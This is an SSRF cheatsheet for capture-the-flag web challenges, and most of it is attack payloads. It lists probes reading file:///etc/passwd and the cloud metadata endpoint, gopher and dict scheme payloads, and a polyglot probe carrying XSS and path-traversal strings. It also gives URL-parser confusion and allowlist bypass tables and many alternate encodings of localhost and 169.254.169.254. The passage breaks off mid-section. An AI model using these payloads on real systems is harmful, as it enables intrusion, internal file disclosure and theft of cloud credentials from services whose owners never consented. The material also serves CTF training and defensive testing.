# SSRF — Hard CTF Web Cheatsheet

> Server-Side Request Forgery. Goal in CTF: turn a `url=` / `image=` / `webhook=` field into an arbitrary outbound request, then escalate to **cloud-creds**, **gopher RCE**, **file read**, or **internal-API pivot**.
> Most "hard" CTF SSRF challenges are *not* "find the bug" — the URL field is obvious. The hard part is **parser confusion + bypassing the allowlist + picking the right scheme**. Optimize for that.

---

## 0. The CTF mental model (read this first)

A modern SSRF challenge has 4 walls:

1. **Reachability wall** — does the server actually fetch your URL? (Some fields are just stored.) Confirm with Collaborator/interactsh.
2. **Parser-confusion wall** — does the *validator* parse the URL the same way the *fetcher* does? Different parsers = the whole bug class. (Orange Tsai 2017.)
3. **Response-readability wall** — can you *see* the response, or is it blind? Blind needs OOB / timing / differential / error oracle.
4. **Target-protocol wall** — `http://` only, or `gopher://` / `file://` / `dict://` / `ldap://` allowed? Decides RCE vs file-read vs port-scan.

Hard CTF = walls 2+3 stacked (parser-split allowlist + blind response). Easy CTF = wall 1 only.
**Always fingerprint the fetcher library before throwing payloads.** The library decides which bypass works.

### What it looks like in a challenge

- A `url=`, `image=`, `avatar_url=`, `target=`, `host=`, `uri=`, `webhook=`, `callback=`, `redirect_uri=`, `feed=`, `import=`, `proxy=`, `endpoint=`, `dest=`, `xml_url=`, `xsl=` parameter.
- "Image preview" / "URL preview" / "link unfurl" / "fetch metadata" features (Slack-style, Discord-style).
- "Import from URL" — RSS, OPML, OpenAPI/Swagger, SAML metadata, OIDC `.well-known`, sitemap.
- Webhooks: Stripe-style, Slack outgoing webhook, GitHub-style.
- A bot/headless visitor (Puppeteer/Playwright) that loads URLs you submit.
- PDF generation from URL/HTML (wkhtmltopdf, WeasyPrint, Chrome headless).
- An XML/SVG/PDF/Office parser (XXE-SSRF surface).
- A "fetch JSON-LD / og:image / favicon" endpoint.
- An admin panel feature: "Test webhook", "Send test notification", "Verify integration".
- OAuth `redirect_uri=`, OpenID `request_uri=`, SAML `RelayState=`.
- A WAF that blocks `127.0.0.1` and `localhost` — that *is* the SSRF challenge.
- Error pages mentioning `requests.exceptions.ConnectionError`, `java.net.ConnectException`, `URLError`, `ECONNREFUSED`, `tls: connection refused` → server *did* try to fetch.
- Stack traces mentioning `httpx`, `axios`, `OkHttp`, `Guzzle`, `Net::HTTP`, `HttpClient`.

### Signals it's an SSRF challenge

- The brief mentions: "URL fetcher", "webhook tester", "image proxy", "PDF render", "XML import", "OAuth callback", "SAML", "screenshot", "preview".
- The brief mentions Cloud (AWS/GCP/Azure) without obvious SSRF surface → cloud-meta is the goal.
- The challenge gives an Intigriti/HTB-style "second" tier (the obvious web bug yields a low-level shell on the front-end, but the flag is on a *backend* IP) → SSRF pivot.
- Network diagram with a "trusted internal network" or "metadata server" subnet drawn → that's the target.

---

## 1. Identification & detection — universal probes

Throw these in *every* URL-shaped field. Order matters: cheapest → loudest.

### 1.1 SSRF sinks — where to look

| Sink class           | Concrete fields                                                        |
|----------------------|------------------------------------------------------------------------|
| Direct URL param     | `url`, `uri`, `link`, `host`, `target`, `dest`, `src`, `to`, `redirect`, `next`, `return`, `out`, `view`, `path`, `continue`, `data`, `reference`, `site`, `html`, `file`, `feed`, `page` |
| Image/media          | `avatar_url`, `image`, `image_url`, `photo`, `picture`, `logo`, `banner`, `cover`, `thumbnail`, `og:image` |
| Webhook              | `webhook`, `webhook_url`, `notify`, `callback`, `endpoint`, `hook`, `notify_url` |
| OAuth / OIDC         | `redirect_uri`, `request_uri`, `client_uri`, `logo_uri`, `tos_uri`, `policy_uri`, `jwks_uri`, `initiate_login_uri`, `sector_identifier_uri` |
| SAML                 | `AssertionConsumerServiceURL`, `metadata`, `RelayState`, `Destination` |
| Import               | `import`, `import_url`, `source`, `swagger`, `openapi`, `schema_url`, `manifest`, `feed_url`, `rss`, `opml` |
| Proxy                | `proxy`, `target`, `via`, `fwd`, `forward_to`                          |
| Headers              | `Host`, `X-Forwarded-Host`, `X-Forwarded-For`, `X-Real-IP`, `Referer`, `User-Agent` (header SSRF if proxied), `Forwarded`, `True-Client-IP`, `X-Original-URL`, `X-Rewrite-URL`, `X-Custom-IP-Authorization`, `X-Originating-IP`, `X-Client-IP`, `X-Wap-Profile`, `X-Pingback` |
| JSON body            | any `*_url` key, nested `{ "source": { "type": "url", "value": ... } }` |
| XML body             | `<?xml ?>` + `<!DOCTYPE ... SYSTEM "...">` + entity references          |
| SVG body             | `<image href="...">`, `<use xlink:href="...">`, `<feImage>`            |
| Markdown             | `![alt](http://...)` images server-renders, `<img src=...>`           |
| GraphQL              | `@import(url:...)` (Apollo Federation), `extend type` from URL, `__schema` introspection over a remote URL |
| OData / JSON-API     | `$expand`, `$ref`, `@odata.context`                                    |

### 1.2 First-shot Collaborator probe

Pop a Burp Collaborator (or interactsh) payload. Send:

```
http://YOUR_COLLAB_ID.oastify.com/
```

Then check DNS *and* HTTP hits in Collaborator. Three outcomes:

- **DNS hit only** → server's DNS resolver fetched (validator did `gethostbyname`) but no HTTP request — possibly blocked by allowlist, or validation step only.
- **HTTP hit** → confirmed SSRF, and you can see the request → check User-Agent header to fingerprint library (see §2).
- **No hit** → not an SSRF sink, or egress-blocked. Try DNS-only schemes; try `gopher://` (some libs leak DNS even when scheme rejected).

### 1.3 The polyglot URL probe (one-liner, drops every signal)

Paste into the field:

```
http://YOUR.oastify.com/?ssti=${{<%[%'"}}%\&xss=<svg/onload=alert(1)>&path=../../../../etc/passwd
```

Collaborator hits = SSRF. Error class in response = framework. Reflected `<svg>` = also XSS. Reflected `/etc/passwd` = also LFI/path-traversal. One shot, many bugs.

### 1.4 Scheme & host probes (run in parallel, one per field)

```
http://YOUR.oastify.com/
https://YOUR.oastify.com/
//YOUR.oastify.com/                               # protocol-relative
http://127.0.0.1/
http://127.0.0.1:22/
http://localhost/
http://[::1]/
http://0.0.0.0/
http://169.254.169.254/                           # cloud meta — always try
file:///etc/passwd
file:///c:/windows/win.ini
gopher://YOUR.oastify.com:80/_GET%20/%20HTTP/1.1
dict://YOUR.oastify.com:11211/stat
ftp://YOUR.oastify.com/
ldap://YOUR.oastify.com/
jar:http://YOUR.oastify.com!/
netdoc:///etc/passwd
```

If the field returns *content* for any → SSRF + content-readable.
If timeouts differ between `127.0.0.1:22` (open) and `127.0.0.1:7` (closed) → port scan signal.
If the response contains "Connection refused" / "ECONNREFUSED" for `127.0.0.1:99999` → server *did* try.

### 1.5 Error-class fingerprint table

| Error fragment in response                           | Fetcher library            |
|------------------------------------------------------|----------------------------|
| `requests.exceptions.*`, `MissingSchema`, `InvalidSchema` | Python `requests`     |
| `urllib.error.URLError`, `URLError: <urlopen error>` | Python `urllib`            |
| `httpx.ConnectError`, `httpx.RemoteProtocolError`    | Python `httpx`             |
| `aiohttp.ClientConnectorError`, `InvalidURL`         | Python `aiohttp`           |
| `pycurl.error`                                       | Python `pycurl`            |
| `axios` / `ECONNREFUSED` + Node stack                | Node `axios`               |
| `node-fetch` / `FetchError`                          | Node `node-fetch`          |
| `got: RequestError`, `got.HTTPError`                 | Node `got`                 |
| `undici` / `fetch failed`                            | Node 18+ fetch / undici    |
| `request: ECONNREFUSED`                              | Node `request` (legacy)    |
| `java.net.ConnectException`, `MalformedURLException` | Java `URL`/`HttpURLConnection` |
| `okhttp3.*` / `IOException: Failed to connect`       | Java OkHttp                |
| `org.apache.http.*`, `HttpHostConnectException`      | Apache HttpClient          |
| `RestClientException`, `ResourceAccessException`     | Spring `RestTemplate`      |
| `WebClientRequestException`                          | Spring `WebClient`         |
| `Jsoup` / `org.jsoup.*`                              | Jsoup                      |
| `cURL error 7`, `cURL error 6`, `cURL error 28`      | PHP cURL                   |
| `failed to open stream: ...`                         | PHP `file_get_contents`    |
| `GuzzleHttp\Exception\ConnectException`              | PHP Guzzle                 |
| `Symfony\Component\HttpClient`                       | Symfony HttpClient         |
| `OpenURI::HTTPError`, `Errno::ECONNREFUSED`          | Ruby open-uri / Net::HTTP  |
| `Faraday::ConnectionFailed`                          | Ruby Faraday               |
| `HTTParty::Error`                                    | Ruby HTTParty              |
| `dial tcp: connection refused`                       | Go `net/http`              |
| `fasthttp: error when connecting`                    | Go fasthttp                |
| `System.Net.WebException`, `HttpRequestException`    | .NET HttpClient/WebClient  |

### 1.6 The "differential" oracle (no errors, no content)

When the field is "validated and then fetched" but you see nothing:

| Test target           | Open port (e.g. :80, :22) | Closed port (e.g. :1) | Filtered/firewalled |
|-----------------------|---------------------------|-----------------------|---------------------|
| Response time         | fast (~ms)                | medium (RST quick)    | slow (timeout)      |
| Status returned       | 200/500 from app          | 502/error             | 504/timeout         |
| Body length           | varies                    | fixed error           | fixed timeout       |

That's the side-channel that turns blind SSRF into a port scanner.

### 1.7 The Burp Collaborator workflow

1. Click "Copy to clipboard" → unique `XXXX.oastify.com`.
2. Paste into every URL-ish field.
3. Wait 60s.
4. Click "Poll now" → check DNS + HTTP interactions.
5. Inspect User-Agent of the HTTP hit → library + version.
6. If only DNS hit, try `gopher://`/`file://` variants — egress to attacker may be blocked but internal egress may work.
7. If nothing, try schemes from §5; try DNS rebinding hostnames (§8).

### 1.8 interactsh setup (offline / no Burp Pro)

```bash
interactsh-client -v
# Records DNS, HTTP, SMB, SMTP, LDAP hits — full protocol matrix
# Subdomain shown is your sink target. Use it like Collaborator.
```

`interactsh-client -dns-only` for stealth probing where the box has no HTTP egress but does DNS resolution (common with cloud-isolated worker nodes).

---

## 2. Per-language URL fetcher fingerprint

What the *server* is using to do the actual fetch decides which bypass works. Read carefully.

### 2.1 Python

| Library         | UA default                          | Follow redirects | Honors `@`-userinfo | gopher | file://  | Notes |
|-----------------|-------------------------------------|------------------|---------------------|--------|----------|-------|
| `requests`      | `python-requests/X.Y.Z`             | yes (3xx)        | yes                 | no     | no       | Honors IPv6 brackets. `verify=True` default. |
| `urllib`        | `Python-urllib/3.X`                 | yes (3xx)        | yes                 | no     | **YES**  | `urlopen('file:///etc/passwd')` works. CTF gold. |
| `urllib3`       | `python-urllib3/X.Y`                | configurable     | yes                 | no     | no       | Used by requests. |
| `httpx`         | `python-httpx/X.Y.Z`                | configurable     | yes                 | no     | no       | HTTP/2 capable. Stricter URL parsing than `requests`. |
| `aiohttp`       | `Python/3.X aiohttp/X.Y`            | yes              | yes                 | no     | no       | Validates URL with `yarl`. |
| `pycurl`        | `PycURL/X.Y libcurl/X.Y`            | yes              | yes                 | YES*   | **YES**  | Same proto matrix as libcurl: gopher, dict, file, ldap, tftp, telnet, smb. *Star — depends on libcurl build. |

**`requests` parses URLs through `urllib3.util.parse_url` — splits on `@` differently from `urlparse`.** Classic parser-confusion bug source.

```python
# What `requests` does internally (simplified):
from urllib3.util import parse_url
u = parse_url("http://expected.com@evil.com/")
# u.host = 'evil.com'  -- the auth part is "expected.com"
```

But Python `urllib.parse.urlparse` gives:
```python
urlparse("http://expected.com@evil.com/").hostname
# 'evil.com'   — same result. BUT: some apps regex on netloc — they get fooled.
```

**Python parser-confusion bug** — `http://google.com\x00@evil.com/`:
- `urllib.parse.urlparse` in Python <=3.9 → `hostname='evil.com'`
- some validators using `.split('@')` → think host is `google.com\x00`

**`urllib` accepts `file://` by default**. If the target uses `urlopen`, always try `file:///etc/passwd`. Always.

### 2.2 Node.js

| Library      | UA default                | Redirects | `@`-userinfo | gopher | file:// | Notes |
|--------------|---------------------------|-----------|--------------|--------|---------|-------|
| `http`/`https` (builtin) | none / configurable | no (manual) | yes | no | no | Pre-Node-15 had `\r\n` smuggling (CVE-2018-12116). Modern is patched. |
| `axios`      | `axios/X.Y.Z`             | yes       | yes          | no     | no      | Honors `proxy:` config — DNS-rebinding-friendly. |
| `node-fetch` | `node-fetch/X.Y`          | yes       | yes          | no     | no      | Uses Node `http` underneath. Pre-2.6.1 had URL parse bugs. |
| `got`        | `got (https://github.com/sindresorhus/got)` | yes | yes | no | no | Strict URL via `url.parse`. |
| `request`    | `node-superagent/X.Y` or none | yes | yes | no | no | Deprecated but everywhere in legacy. Vulnerable to many tricks. |
| `undici`     | `node` / `undici/X.Y`     | configurable | yes | no | no | Node 18+ builtin `fetch` uses undici. WHATWG URL parser. |
| `superagent` | `node-superagent/X.Y`     | yes       | yes          | no     | no      | |

**The Node WHATWG URL parser (`new URL()`) is stricter** than legacy `url.parse()`. Apps that *validate* with `new URL()` but *fetch* with `request()` (legacy parser) → classic parser split.

Example:
```javascript
// Validator
const u = new URL(userInput);
if (u.hostname !== 'allowed.com') throw 'no';
// Fetcher (uses different parser internally)
http.get(userInput);   // <-- legacy parser, different result
```

The `legacy` `url.parse('http://allowed.com\\@evil.com/')` returns host=`allowed.com\`, but `new URL('http://allowed.com\\@evil.com/')` normalizes the backslash to a slash → host=`allowed.com`. Different parsers, different hosts, *bug*.

### 2.3 Java

| Library                 | UA default            | Redirects | `@`-userinfo | gopher | file:// | Notes |
|-------------------------|-----------------------|-----------|--------------|--------|---------|-------|
| `java.net.URL`+`openConnection()` | `Java/1.X`  | yes        | yes          | no     | **YES** | Honors `jar:`, `netdoc:`, `mailto:`, `ftp:`. `file://` works. Old `gopher` removed Java 5+. |
| `HttpURLConnection`     | `Java/X`              | yes       | yes          | no     | yes     | Same as above. |
| `OkHttp`                | `okhttp/X.Y.Z`        | yes       | yes          | no     | no      | Uses `HttpUrl.parse`. Strict. |
| `Apache HttpClient`     | `Apache-HttpClient/X.Y` | configurable | yes      | no     | no      | Most lenient Java client — accepts weird IPs. |
| `RestTemplate` (Spring) | `Apache-HttpClient/X.Y` (default) | yes | yes | no  | no      | Wraps HttpClient/OkHttp/SimpleClientHttpRequestFactory. |
| `WebClient` (Spring 5+) | `ReactorNetty/X.Y`    | yes       | yes          | no     | no      | Reactive. Uses Netty. |
| `Jsoup`                 | `Jsoup/X.Y`           | yes       | yes          | no     | no      | HTML parser w/ fetcher. Very lenient URL. |

**`java.net.URL` accepts `file://`!** A `URL(userInput).openStream()` call → file disclosure if scheme not filtered.

**`jar:http://evil/x.jar!/META-INF/...`** — Java jar protocol fetches a remote ZIP then reads a member → SSRF + zip slip.

### 2.4 PHP

| Function/Lib            | UA default            | Redirects | `@`-userinfo | gopher | file:// | Notes |
|-------------------------|-----------------------|-----------|--------------|--------|---------|-------|
| `file_get_contents`     | `PHP/X.Y`             | no        | yes          | yes    | **YES** | **All wrappers active by default**: `file://`, `http://`, `ftp://`, `php://`, `data://`, `compress.zlib://`, `expect://`, `glob://`. Massive sink. |
| `fopen`/`fread`         | as above              | n/a       | yes          | yes    | YES     | Same as above. |
| `curl_init`/`curl_exec` | none (config)         | configurable | yes      | YES    | YES     | Full libcurl proto matrix: `gopher`, `dict`, `tftp`, `smtp`, `ldap`, `ftp`, `pop3`, `imap`, `telnet`, `file`, `smb`. CTF GOLD. |
| `Guzzle` (default)      | `GuzzleHttp/X`        | yes       | yes          | no     | no      | Built on cURL adapter or stream — depends on config. With cURL adapter, gopher works. |
| `Symfony HttpClient`    | `Symfony HttpClient/X.Y` | yes    | yes          | no     | no      | Native or cURL backend. cURL backend = gopher. |

**PHP `file_get_contents('php://filter/convert.base64-encode/resource=/etc/passwd')`** = LFI primitive, can chain through SSRF if PHP is the fetcher.

**PHP `curl_exec` with `CURLOPT_FOLLOWLOCATION=true`** + a redirect to `gopher://` → many older challenges. Modern PHP may set `CURLOPT_PROTOCOLS=CURLPROTO_HTTP|CURLPROTO_HTTPS` but that lock is *application-level* — often missing in CTF code.

### 2.5 Ruby

| Library         | UA default          | Redirects | `@`-userinfo | gopher | file:// | Notes |
|-----------------|---------------------|-----------|--------------|--------|---------|-------|
| `open-uri`      | `Ruby` / app-set    | yes        | yes          | no     | (no in modern) | Pre-Ruby 2.7, `open('file:///etc/passwd')` worked. Modern Ruby blocks `file://` in `open-uri`. |
| `Net::HTTP`     | `Ruby`              | no (manual)| yes          | no     | no      | Raw HTTP — strict. |
| `RestClient`    | `rest-client/X.Y`   | yes        | yes          | no     | no      | Wraps Net::HTTP. |
| `Faraday`       | `Faraday vX`        | configurable | yes        | no     | no      | Multiple adapters; net_http_persistent, typhoeus (cURL — gopher possible), etc. |
| `HTTParty`      | `Ruby`              | yes        | yes          | no     | no      | |

**`open-uri` is the Ruby SSRF classic** — `open(user_url)` even returns the body directly. Always probe Ruby targets with file scheme on older versions.

### 2.6 Go

| Library      | UA default            | Redirects | `@`-userinfo | gopher | file:// | Notes |
|--------------|-----------------------|-----------|--------------|--------|---------|-------|
| `net/http`   | `Go-http-client/1.1`  | yes       | yes          | no     | no      | Strict; URL parsed by `net/url`. |
| `fasthttp`   | `fasthttp`            | configurable | yes      | no     | no      | High-performance. Slightly different URL parsing than `net/url`. |

Go is fairly strict. SSRF in Go targets is more about *what* you fetch (cloud meta, internal services) and less about parser tricks. Look for explicit `http://` allowlist regex bypass.

### 2.7 .NET

| Library             | UA default                | Redirects | `@`-userinfo | gopher | file:// | Notes |
|---------------------|---------------------------|-----------|--------------|--------|---------|-------|
| `HttpClient`        | none (configurable)       | yes       | yes          | no     | no      | Strict `Uri` parser. |
| `WebClient`         | none                      | yes       | yes          | no     | **YES** | Legacy; supports `file://`. CTF gold. |
| `HttpWebRequest`    | none                      | yes       | yes          | no     | no      | Legacy. |

**`WebClient.DownloadString("file://server/share/file")`** → SMB NTLM theft on .NET targets.

---

## 3. URL-parser confusion attacks (the heart of modern SSRF)

This section is the bread-and-butter Orange-Tsai-style SSRF — when **validator** and **fetcher** use *different* URL parsers, they disagree on what the host is. Every modern allowlist bypass lives here.

### 3.1 Where the parser splits

```
        scheme   userinfo                  host        port     path
       /-----\ /-------\               /---------\   /----\  /-------\
URL =  http   ://  user:pass    @    evil.com    :  80    /a/b/c?q=1#frag
                  \-----------/      \---------/         \--/
                       (1)              (2)              (3)
```

A naive validator does `re.match(r'^https?://allowed\.com/', url)` — they get fooled when the *real host* (2) isn't where they look.

### 3.2 The classic confusion table

Test all of these. The "fetcher host" column is what the *server* will actually connect to with the indicated library.

| Payload                                          | Naive validator thinks host is | Real fetcher host (most libs) | Notes |
|--------------------------------------------------|--------------------------------|-------------------------------|-------|
| `http://expected.com@evil.com/`                  | `expected.com`                 | `evil.com`                    | RFC 3986 userinfo — fetcher uses `@`-delimited host. |
| `http://expected.com:80@evil.com/`               | `expected.com:80`              | `evil.com`                    | Userinfo with port-look-alike. |
| `http://evil.com#expected.com/`                  | matches `expected.com` if regex sloppy | `evil.com` | Fragment is client-only — fetcher drops `#...`. |
| `http://evil.com?expected.com/`                  | matches `expected.com` substring | `evil.com` | Query string. |
| `http://evil.com\@expected.com/`                 | `evil.com\` or `expected.com`  | depends — Node WHATWG normalizes `\` to `/` | Backslash trick. |
| `http://expected.com\\@evil.com/`                | `expected.com` (some parsers)  | `evil.com` (others) | Variation. |
| `http://expected.com%2F@evil.com/`               | `expected.com/` (URL-decoded)  | `evil.com`                    | %2F in userinfo. |
| `http://expected.com%252F@evil.com/`             | `expected.com%2F`              | varies                        | Double-encoded. |
| `http://evil.com/expected.com/`                  | path substring match           | `evil.com`                    | Allowlist substring bypass. |
| `http://expected.com.evil.com/`                  | `expected.com.evil.com`        | `expected.com.evil.com`       | Suffix match bypass. |
| `http://evil.com.expected.com/`                  | matches `expected.com` at end  | `evil.com.expected.com`       | If DNS owns `expected.com`, attacker wins. |
| `http://localhost.evil.com/`                     | suffix-validates as evil.com   | resolves to wherever DNS points (could be `127.0.0.1`!) | Spoofed rDNS. |
| `http://127.0.0.1.nip.io/`                       | suffix=`nip.io`                | resolves to `127.0.0.1`       | DNS wildcard service. |
| `http://evil.com\#@expected.com/`                | confusing                      | `evil.com`                    | Backslash + fragment. |
| `http://expected.com:80?@evil.com/`              | `expected.com`                 | varies                        | Port + query. |
| `http://[expected.com]@evil.com/`                | parser-confused                | varies                        | IPv6-bracket trick. |
| `http://0:80/`                                   | `0` (parser may reject)        | `0.0.0.0` → connects to localhost on most OSes | Linux interprets `0` as localhost. |
| `http://[::]:80/`                                | IPv6 wildcard                  | `0.0.0.0`-equivalent          | IPv6 unspecified address. |
| `http://[::1]:80/`                               | IPv6 loopback                  | `127.0.0.1`                   | IPv6 loopback. |
| `http://[0:0:0:0:0:ffff:127.0.0.1]/`             | "IPv6"                         | `127.0.0.1`                   | IPv4-mapped IPv6. |
| `http:/\evil.com/`                               | scheme + slash chaos           | `evil.com` (WHATWG)           | Mixed slash. |
| `http:evil.com/`                                 | rejected by strict, accepted by lenient | varies                | Schemeless-host. |
| `http://evil.com#@expected.com/`                 | parses as evil.com + fragment  | `evil.com`                    | |
| `http://expected.com:@evil.com/`                 | empty-port + userinfo          | `evil.com`                    | |
| `http:///evil.com/`                              | empty host (some parsers)      | `evil.com` (some)             | Triple-slash. |
| `http://evil.com:80#@expected.com/`              | confusing                      | `evil.com`                    | |

### 3.3 Parser-A vs parser-B (the classic CTF bug)

When the source is something like:
```python
# Validator (uses urlparse)
from urllib.parse import urlparse
host = urlparse(url).hostname
if not host.endswith('.allowed.com'):
    abort(400)

# Fetcher (uses requests, which uses urllib3.util.parse_url)
import requests
requests.get(url)
```

Both `urlparse` and `parse_url` normalize most things the same, but they disagree on:

- Non-ASCII characters in host (`http://example.com\xa0evil.com/`)
- `\` vs `/` in path
- `@` with embedded `:` and port
- Empty hosts with userinfo
- IPv6 with embedded IPv4 (`[::ffff:127.0.0.1]` vs `[::ffff:7f00:1]`)
- Trailing dots (`example.com.`) — some normalize, some don't

**CTF tactic**: when you see two parsers in the source, send each pair-bypass payload from §3.2 and see which combination splits them.

### 3.4 URL normalization bugs

| Payload                                | Bug                                                                     |
|----------------------------------------|-------------------------------------------------------------------------|
| `http://allowed.com/../private`        | path-traversal in URL — backend goes to `/private`                       |
| `http://allowed.com/./../private`      | dot-segment chains                                                       |
| `http://allowed.com//evil.com/`        | double slash — RFC says it's "two empty path segments" but some clients re-parse |
| `http://allowed.com/?@evil.com/`       | the `?` opens a query string; if a regex isn't anchored, `@evil.com/` is treated like path/userinfo by re-parse |
| `http://allowed.com#fragment/../evil`  | fragment with traversal — some fetchers drop fragment first, then re-encode |
| `http://allowed.com\x09evil.com/`      | TAB byte — most parsers strip whitespace, some don't |
| `http://allowed.com\x00evil.com/`      | null byte — Python pre-3.10, Java pre-recent, many libs split here |
| `http://allowed.com\nevil.com/`        | newline — older versions of Node/Python honored partial split |
| `http://allowed.com\revil.com/`        | CR |
| `http://allowed.com.\x00.evil.com/`    | combined |

### 3.5 Whitespace / control char tricks

Some parsers `strip()` whitespace before parsing. Some only trim, some keep. Some only trim leading. Combine with `@`:

```
http://  expected.com  @evil.com/
http://%09expected.com%09@evil.com/
http://\t expected.com @evil.com/
```

### 3.6 Triple-encoding tricks

Some validators decode once, fetchers decode twice (or zero). Try every level:

```
http://expected.com%2540evil.com/     # %25 = %, full decode = %40 = @
http://expected.com%252540evil.com/   # triple
http://expected.com%2540%2540evil.com/
```

### 3.7 Schemes mixed case

| Try         | Effect                                              |
|-------------|-----------------------------------------------------|
| `HTTP://`   | most parsers accept; some allowlists `lower()` it   |
| `hTtP://`   | mixed                                                |
| `HtTp://`   | mixed                                                |
| `httP://`   | mixed                                                |
| `http://`   | standard                                            |
| `HTTPS://`  | mixed                                               |

### 3.8 Punycode tricks

For domain allowlists that *don't* normalize Unicode:

```
http://xn--evil.com/                                   # punycode literal
http://еvil.com/                                       # Cyrillic 'е'
http://allоwed.com/                                    # Cyrillic 'о' substituted in "allowed"
http://allowed.com.xn--something/                      # punycode subdomain
```

### 3.9 Userinfo + special chars

When `:` and `@` filtered, try:

```
http://expected.com%3a80%40evil.com/                   # encoded :@
http://expected.com%2540evil.com/                      # encoded @
```

---

## 4. IP address bypass arsenal — every way to write 127.0.0.1 / 169.254.169.254 / internal IPs

This is the comprehensive table. The validator regex `^(127\.|10\.|172\.(1[6-9]|2[0-9]|3[01])\.|192\.168\.|169\.254\.)` ≠ the kernel's `getaddrinfo`. Use the gap.

### 4.1 Localhost (127.0.0.1) bypass table

| Form                                       | Type                  | Notes |
|--------------------------------------------|-----------------------|-------|
| `127.0.0.1`                                | canonical             | obvious — always blocked |
| `0`                                        | abbreviated           | Linux: connect to `0.0.0.0` → routes to loopback |
| `0.0.0.0`                                  | wildcard              | binds to all; on Linux/macOS routes to localhost |
| `127.1`                                    | short-form dotted     | C `inet_aton` fills middle zeros |
| `127.0.1`                                  | three-part            | `127.0.0.1` |
| `127.000.000.001`                          | zero-padded           | |
| `2130706433`                               | decimal (32-bit)      | `inet_aton` accepts |
| `0x7f000001`                               | hex (32-bit)          | `inet_aton` |
| `0x7f.0.0.1`                               | hex first octet       | `inet_aton` mixed |
| `0x7f.0x0.0x0.0x1`                         | all hex               | |
| `0x7F000001`                               | uppercase hex         | |
| `017700000001`                             | octal (32-bit, leading 0) | `inet_aton` octal — full address |
| `0177.0.0.1`                               | octal first octet     | leading zero ⇒ octal interpretation |
| `0177.0.0.01`                              | partial octal         | |
| `0177.00.00.01`                            | all octal             | |
| `127.0.0.0x1`                              | mixed hex/dec         | |
| `127.0.0.0X1`                              | uppercase X           | |
| `localhost`                                | hostname              | always tried |
| `LOCALHOST`                                | uppercase             | case-insensitive resolution |
| `LocaLhOsT`                                | mixed case            | |
| `localhost.`                               | trailing dot (FQDN)   | DNS canonicalization |
| `localhost.localdomain`                    | RHEL-style hostname   | resolves to 127.0.0.1 in /etc/hosts on many distros |
| `[::1]`                                    | IPv6 loopback         | brackets required |
| `[::1%eth0]`                               | IPv6 zone-id          | scope-qualified loopback |
| `[::ffff:127.0.0.1]`                       | IPv4-mapped IPv6      | full form |
| `[::ffff:7f00:1]`                          | IPv4-mapped IPv6 hex  | shortened form |
| `[0:0:0:0:0:ffff:127.0.0.1]`               | explicit IPv4-mapped  | |
| `[0:0:0:0:0:0:0:1]`                        | IPv6 loopback expanded| |
| `[::]`                                     | IPv6 unspecified      | Linux: equivalent to 0.0.0.0 → loopback |
| `[0::1]`                                   | mixed-zero short      | |
| `0177.0.0.1`                               | octal-classic         | (re-listed for emphasis) |
| `0x7f.1`                                   | hex + short           | |
| `127.0.0.1.`                               | trailing dot          | DNS canonicalization — bypasses suffix match |
| `127.0.0.1.nip.io`                         | DNS wildcard          | resolves to 127.0.0.1 |
| `127-0-0-1.nip.io`                         | DNS wildcard (dashes) | |
| `127.0.0.1.sslip.io`                       | DNS wildcard, has cert| |
| `127.0.0.1.xip.io`                         | DNS wildcard (legacy) | xip.io sometimes down |
| `customer1.app.localhost`                  | wildcard `*.localhost`| RFC 6761 — many libs resolve to 127.0.0.1 |
| `0.0.0.1`                                  | C inet_aton: routes to localhost | |
| `127.0.0.1#evil.com`                       | fragment-trick combined | |
| `spoofed.attacker.com`                     | rDNS to 127.0.0.1     | A record points to 127.0.0.1 |
| `rebind.attacker.com`                      | DNS rebinding         | TTL=0, swaps to 127.0.0.1 mid-validation |
| `127.0.0.0/8`                              | CIDR range            | any IP in 127/8 is loopback on Linux |
| `127.255.255.254`                          | top of loopback range | many testers forget /8 |

### 4.2 AWS metadata (169.254.169.254) bypass table

| Form                                       | Notes |
|--------------------------------------------|-------|
| `169.254.169.254`                          | canonical |
| `2852039166`                               | decimal 32-bit |
| `0xa9fea9fe`                               | hex 32-bit |
| `0xA9.0xFE.0xA9.0xFE`                      | hex per-octet |
| `0xa9.0xfe.0xa9.0xfe`                      | lowercase hex |
| `025177524776`                             | octal 32-bit |
| `0251.0376.0251.0376`                      | octal per-octet |
| `169.254.43518`                            | shortform |
| `169.16689662`                             | shortform shorter |
| `[::ffff:169.254.169.254]`                 | IPv4-mapped IPv6 |
| `[::ffff:a9fe:a9fe]`                       | IPv4-mapped IPv6 hex |
| `[0:0:0:0:0:ffff:a9fe:a9fe]`               | explicit |
| `instance-data`                            | AWS resolves `instance-data` to 169.254.169.254 in EC2! |
| `metadata`                                 | AWS shortcut |
| `metadata.tinyproxy.org`                   | published rDNS to 169.254.169.254 |
| `169.254.169.254.nip.io`                   | DNS wildcard |
| `169-254-169-254.nip.io`                   | DNS wildcard dashes |
| `r.metadata`                               | varies by env |

### 4.3 GCP metadata (metadata.google.internal / 169.254.169.254)

| Form                                       | Notes |
|--------------------------------------------|-------|
| `metadata.google.internal`                 | canonical hostname (works inside GCE) |
| `metadata`                                 | short |
| `metadata.google`                          | partial |
| `169.254.169.254`                          | same IP as AWS! |
| `[fd00:ec2::254]`                          | GCP IPv6 metadata (newer instances) |
| `metadata.google.internal.`                | trailing dot |

### 4.4 Internal IP space (RFC1918 + link-local)

| Range            | Common targets                                    |
|------------------|---------------------------------------------------|
| `10.0.0.0/8`     | AWS VPC internal, corp LAN                        |
| `172.16.0.0/12`  | Docker default bridge (`172.17.0.1` = host)        |
| `192.168.0.0/16` | home / lab                                         |
| `169.254.0.0/16` | link-local; **169.254.169.254** = metadata        |
| `127.0.0.0/8`    | loopback (full /8, not just .1)                    |

**Docker host from inside a container**: `172.17.0.1`. Also `host.docker.internal` on Docker Desktop.

**Kubernetes**: `kubernetes.default.svc.cluster.local`, `10.96.0.1` (default API server cluster-IP).

### 4.5 IPv6 tricks

```
http://[::]/                          # ::  = 0.0.0.0 = localhost
http://[::1]/                         # loopback
http://[0:0:0:0:0:ffff:127.0.0.1]/    # IPv4-mapped IPv6 → loopback
http://[::ffff:7f00:1]/               # same in hex
http://[fe80::1%eth0]/                # link-local with zone-id
http://[2001:db8::1]/                 # documentation prefix — for blue-team probes
http://[2001:4860:4860::8888]/        # Google public DNS
http://[::ffff:a9fe:a9fe]/            # IPv4-mapped to 169.254.169.254
```

### 4.6 Wildcards for proving allowlist bypass

```
http://my.allowed-prefix.attacker.com/
http://expected.com.attacker.com/
http://attacker.com/expected.com/
http://attacker.com/?expected.com
http://attacker.com#expected.com
http://attacker.com@expected.com    # reversed — sometimes works
```

### 4.7 Trailing dot

